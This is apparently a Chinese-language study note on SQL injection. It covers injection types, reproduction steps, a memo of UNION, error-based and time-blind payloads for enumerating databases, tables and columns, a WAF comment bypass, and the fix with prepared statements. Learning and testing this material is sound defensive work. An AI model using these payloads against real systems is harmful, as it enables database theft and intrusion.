# SQL Injection（SQL 注入）

## 一句话原理
应用把用户输入直接拼进 SQL 语句，输入里的引号改变了语句结构。

## 四种类型

| 类型 | 判断方法 | 典型 payload |
|---|---|---|
| 联合查询（UNION） | 有回显，能直接看到查询结果 | `' UNION SELECT 1,2,3-- -` |
| 报错注入 | 页面回显数据库报错 | `' AND extractvalue(1,concat(0x7e,version()))-- -` |
| 布尔盲注 | 无回显，但页面内容有真假差异 | `' AND 1=1-- -` vs `' AND 1=2-- -` |
| 时间盲注 | 无回显，无差异 | `' AND SLEEP(5)-- -` |

## 复现步骤

1. 判断注入点：`'` 看是否报错，`' and 1=1-- -` vs `' and 1=2-- -` 看返回差异
2. 判断字段数：`' order by 1-- -` 逐次加数字直到报错
3. 找回显位：`' union select 1,2,3-- -`
4. 取数据：`' union select 1,database(),user()-- -`

## Payload 备忘

```
'                      判断是否可注入
' and 1=1-- -          真
' and 1=2-- -          假
' order by 3-- -       判断字段数
' union select 1,2,3-- -      找回显位
' union select 1,database(),3-- -
' union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database()-- -
' union select 1,group_concat(column_name),3 from information_schema.columns where table_name='users'-- -
' and sleep(5)-- -     时间盲注验证
```

## 注释符区别

| 写法 | 数据库 | 注意 |
|---|---|---|
| `-- ` | 通用 | MySQL 后必须有一个空格 |
| `#` | MySQL | 在 URL 里要编码成 `%23` |
| `/* */` | 通用 | 可内联，绕 WAF 常用 `/**/` |

## 为什么有效
用户输入 `'` 闭合了原本的字符串，后面的 `or 1=1` 变成了 SQL 逻辑的一部分。

## 危害
绕登录、拖库、读写文件（`into outfile`）、部分情况下 RCE。

## 修复方案
用预编译（Prepared Statement），参数和语句分离。**不要用字符串拼接 + 转义函数。**

## 面试会问
- 预编译为什么能防注入？→ 语句结构先编译固定，参数永远被当数据
- 什么情况下预编译也防不住？→ 表名/列名/ORDER BY 后不能参数化，只能白名单

## 我的疑问
-
